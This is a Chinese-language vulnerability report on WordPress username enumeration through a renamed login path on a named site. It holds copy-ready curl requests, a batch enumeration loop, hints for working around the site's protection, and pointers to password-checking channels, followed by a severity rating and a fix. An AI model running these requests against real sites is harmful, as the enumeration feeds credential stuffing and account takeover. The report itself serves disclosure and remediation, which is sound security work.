# WordPress 登录别名路径的 log 维度用户名枚举（wp-login 失败文案未归一化）

## 0. 结论与边界（先读）

- 信道：`POST /<自定义登录 slug>/?action=login`（本案 `https://buycard.vip/secure-access/?action=login`，底层就是 WordPress 核心 wp-login 处理器，只是被改到了非默认 slug）。
- 判据：**同一端点、同一出口、仅 `log` 取值不同**，服务端回吐两套完全不同的失败文案：
  - 账号**存在** → `The password you entered for the username <strong>X</strong> is incorrect.`
  - 账号**不存在** → `The username <strong>X</strong> is not registered on this site. If you are unsure of your username, try your email address instead.`
- 两条分支都是 **HTTP 200**，所以不能靠状态码判；靠**文案**（主判据）+ 字节数（旁证）双读。
- 能力边界：仅泄露「该用户名/邮箱是否注册」。**未取得任何口令、未获得会话、未触发后台**，故定级 low。它的价值是给口令审计做免费前置筛选，而不是自身可提权。
- 与同站其它枚举信道的区别见 §7（**不是重复条目，勿合并**）。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 凭据 | 无。零账号、零 Cookie、零 token、无 nonce |
| 登录入口 | 需要先定位**自定义登录 slug**。目标常见 `wp-login.php` 直连 404 或被 Turnstile 挡，此时从首页/`/my-account/` 的登录链接、`robots.txt`、`sitemap.xml` 找别名（本案 `/secure-access/`） |
| Cookie | **不需要先 GET**。POST 时自设 `Cookie: wordpress_test_cookie=WP%20Cookie%20check` 即可进入登录分支（否则 WP 会先回「Cookies are blocked or not supported」提示页） |
| 出口 | 必须能拿到干净 200；Cloudflare `403 Attention Required!`（约 5.6KB）会污染全部样本，结论作废 |
| 源 IP | 建议 `curl --interface <自有地址> --noproxy '*'` 固定源地址，避免代理改写出口导致字节/文案基线漂移 |
| 节奏 | 串行、间隔 ≥3s；每 20~30 发重跑一次出口自检 |

## 2. 复现步骤（curl，可直接照抄）

```bash
T=https://buycard.vip
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36'
IP=<自有源地址>          # 可省略；省略时用默认出口

# --- 2.0 出口自检（必须先做；不 200 就换出口，全部样本作废）---
curl -sk --noproxy '*' --interface "$IP" -A "$UA" "$T/cdn-cgi/trace"     -o /dev/null -w 'trace %{http_code}\n'
curl -sk --noproxy '*' --interface "$IP" -A "$UA" "$T/wp-links-opml.php" -o /dev/null -w 'opml  %{http_code} %{size_download}\n'
#   期望：trace 200；opml 200 / 186B

# --- 2.1 阳性基线：已知存在的账号 + 任意错口令 ---
curl -sk --noproxy '*' --interface "$IP" -A "$UA" -o body_admin.html \
  -w 'admin   %{http_code} %{size_download}\n' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Cookie: wordpress_test_cookie=WP%20Cookie%20check' \
  --data-binary "log=admin&pwd=zzz_notreal_pw_999&redirect_to=$T/wp-admin/&testcookie=1&action=login" \
  "$T/secure-access/?action=login"
#   实测：200 / 11268B
#   <div id="login_error"><p><strong>Error:</strong> The password you entered for the username
#     <strong>admin</strong> is incorrect. <a href="...action=lostpassword">Lost your password?</a></p></div>
#   并且 <input type="text" name="log" id="user_login" value="admin" .../>

# --- 2.2 阴性基线：随机不存在的用户名（每次换随机串，别复用）---
U=zzznotexist9x8q7q
curl -sk --noproxy '*' --interface "$IP" -A "$UA" -o body_zzz.html \
  -w 'random  %{http_code} %{size_download}\n' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Cookie: wordpress_test_cookie=WP%20Cookie%20check' \
  --data-binary "log=$U&pwd=zzz_notreal_pw_999&redirect_to=$T/wp-admin/&testcookie=1&action=login" \
  "$T/secure-access/?action=login"
#   实测：200 / 11244B
#   <div id="login_error"><p><strong>Error:</strong> The username <strong>zzznotexist9x8q7q</strong>
#     is not registered on this site. If you are unsure of your username, try your email address instead.</p></div>
#   并且 <input type="text" name="log" id="user_login" value="" .../>

# --- 2.3 一句话判读（正文抓 login_error 段，别只卡字节）---
grep -o 'id="login_error".\{0,240\}' body_admin.html
grep -o 'id="login_error".\{0,240\}' body_zzz.html
# 可用 diff 直接看差异：diff body_admin.html body_zzz.html
```

请求四要素（缺一可能落到别的分支）：

| 要素 | 值 |
|---|---|
| URL | `/secure-access/?action=login`（slug 随目标变，`?action=login` 必带） |
| Body | `log=<用户名或邮箱>&pwd=<任意错误口令>&redirect_to=<T>/wp-admin/&testcookie=1&action=login` |
| Header | `Content-Type: application/x-www-form-urlencoded` |
| Cookie | `wordpress_test_cookie=WP%20Cookie%20check`（手工造，模拟已过 testcookie 探测） |

批量时只改 `log`：

```bash
while read -r u; do
  [ -z "$u" ] && continue
  code=$(curl -sk --noproxy '*' -A "$UA" -o o.body -w '%{http_code}' \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    -H 'Cookie: wordpress_test_cookie=WP%20Cookie%20check' \
    --data-binary "log=$u&pwd=zzz_notreal_pw_999&redirect_to=$T/wp-admin/&testcookie=1&action=login" \
    "$T/secure-access/?action=login")
  msg=$(grep -o 'id="login_error".\{0,160\}' o.body | tr -d '\n')
  case "$msg" in
    *"password you entered"*) echo "$u|EXISTS|$code" ;;
    *"is not registered"*)    echo "$u|ABSENT|$code" ;;
    *)                        echo "$u|UNKNOWN($code)|$msg" ;;   # 403=CF 拦截，丢弃
  esac
  sleep 3
done < names.txt
```

## 3. 判据

| 分支 | 文案（逐字） | HTTP | 本实例字节 |
|---|---|---|---|
| 用户名存在·口令错 | `The password you entered for the username <strong>X</strong> is incorrect.` | 200 | 11268B（admin）/ 11272B（support） |
| 用户名不存在 | `The username <strong>X</strong> is not registered on this site. If you are unsure of your username, try your email address instead.` | 200 | 11244B |
| 邮箱形态·存在 | 同第一条文案（走 email 分支） | 200 | 11525B（admin@buycard.vip） |
| CF 拦截 | `Attention Required!` 挑战页 | 403 | 约 5674B —— **不是判定结果** |

要点：

1. **文案是主判据，字节是旁证**。11268/11244 这套数字是站点模板相关的，换站点会整体平移，但「存在分支比不存在分支多出『password … incorrect』那段」这一相对关系通常保留。首次用必须自己打双基线标定。
2. 本实例还观察到第三条旁证：`存在` 分支会回填 `<input name="log" value="admin">`，`不存在` 分支回填 `value=""`。**属模板行为，不同站/不同插件可能相反，只可作参考，不可单独作判据。**
3. 并发稳定性：8 个源 IP × 每 IP 6 发，存在分支全部 11268B、零漂移 —— 说明这不是渲染抖动，是确定性二值。
4. 与 CF 封禁态互斥：封禁是 403/5674B 且 body 为 CF 挑战页，因此不会把封禁误判成「账号不存在」——但前提是**每条响应都先看 content-type/body 前缀**。

## 4. 为什么这条通道值得单独记（关键机理）

本站默认 `wp-login.php` 侧挂有 Cloudflare Turnstile（无 token 直接挡）。但这个别名路径 `/secure-access/` **没有**接 Turnstile：只要 POST 带一个自造的 `wordpress_test_cookie` 就能直达核心 `wp_authenticate` 逻辑，并且不需要先 GET 页面拿任何 nonce/token。

通用结论：**「wp-login 被 Turnstile / 图形码 / WAF 规则保护」不等于「登录失败文案被归一化」**。任何把登录入口改名的插件（WPS Hide Login、iThemes Security、自定义 `login_url` filter、主题自定义 action）都只改路由，不改核心的错误分支；核心 wp-login 的 `invalid_username` / `incorrect_password` 两条 `WP_Error` 文案默认就是可区分的。找到别名 ≈ 找回一整条零防护的枚举/口令校验面。

## 5. 常见失败原因（踩坑清单）

1. **不找别名只打 `wp-login.php`** → 404 / Turnstile 挑战页，误判「站点没有登录口」。先翻首页与 `/my-account/` 的 `<form action=...>` 和老式 `/wp-login.php?action=login` 跳转链。
2. **不设 `wordpress_test_cookie`** → 返回「Cookies are blocked or not supported...」提示页（约 3~4KB），两种账号同形，看起来像「无差异」。
3. **两个样本用不同 IP / 不同 UA / 不同出口** → 字节基线漂移，`11244 vs 11268` 这种 24B 差会被淹没。严格保持除 `log` 外全同。
4. **拿 403 当阴性** → CF 拦截页约 5.6KB 且含 `Attention Required!`，必须先判出口健康（`/cdn-cgi/trace` 或 `/wp-links-opml.php` 200）。
5. **只打一次就下结论** → 存在性 oracle 必须阳性（已知存在账号）+ 阴性（随机不存在账号）各 ≥2 次。
6. **站点装了失败信息归一化插件**（如各类 login security / 防枚举插件把两句都改成同一句）→ 文案差分消失，此路即废；此时退到 REST 侧信道（`wp/v2/users/me` Basic Auth 三态、`account/status`、`lost-password` notice），见 §7。
7. **邮箱 vs 用户名混判**：`log=` 填邮箱会走 email 分支，字节更大；如果只标定了用户名的字节，会把正常的 email 分支误判成异常。双形态各自标定一次。

## 6. 证伪条件

出现任一即说明本条不成立/需重测：

1. 已知存在的账号（如 admin）返回 `is not registered on this site`；
2. 随机不存在用户名返回 `password you entered ... is incorrect`；
3. 存在/不存在两类的 login_error 文案与长度完全一致（站点已归一化）；
4. 所有请求一律 403 且 body 含 `Attention Required!`（出口被封，不是结论）。

## 7. 与同站其它枚举信道的区别（勿合并）

| 信道 | 判据形态 | 覆盖对象 | 副作用 |
|---|---|---|---|
| **本条**：`/secure-access/?action=login` 表单 | 200 vs 200，`login_error` 文案逐字不同（+ 24B 级字节差） | WP 核心 `wp_users`（用户名 + 邮箱两形态） | 无（只失败一次登录） |
| `/?rest_route=/wp/v2/users/me` + Basic Auth | 401/98B、143B `invalid_username`、121B `incorrect_password` | WP 用户名，且顺带提供无限口令校验 | 无 |
| `/?rest_route=/buycard-payment-control/v1/account/status` | JSON `mode=sign_in` / `mode=create` | 自研电商账号表（**与 wp_users 不是同一集合**，勿互相推断） | 无 |
| `/my-account/lost-password/` 表单 | 限频提示 vs `Invalid username or email.`（200 vs 200，约 47B） | 同上 | **每次对真实账号真实发信**，不可批量 |

注意：**自研账号表与 `wp_users` 是两个集合**（本案实测 `wpdev` 在 wp_users 存在却在 account/status 判 create）。做口令审计前先确认你枚举到的账号属于哪个认证链。

## 8. 影响与修复

- 影响：任意匿名者零凭据即可逐个试出用户名/邮箱是否注册，并机器化二值判定，构成口令审计（凭据复用、弱口令、撞库）的前置筛选面。单独看 severity low；若叠加「登录口无限速/无锁定」（本案 `account/login` 侧已单独记录），可升 medium。
- 修复：统一两条分支的文案与响应体（如一律 `Invalid username or password.`），并保证别名登录路径同样接入 Turnstile/限速；不要在 `invalid_username` / `incorrect_password` 上保留可区分文案。

## 9. 复现产物（本实例）

2026-11-11 06:00~06:13 UTC，本机 Linux，`curl --interface <自有 IPv6> --noproxy '*'`，UA=Chrome139，全部请求只打目标主站。
原始文件：`tc1.html`、`tc1.hdr`、`P_test1.html`、`pt_Q1.log`、`conc_test.log`、`body_admin.html`、`body_zzz.html`（后两者 `diff` 即文案差异）。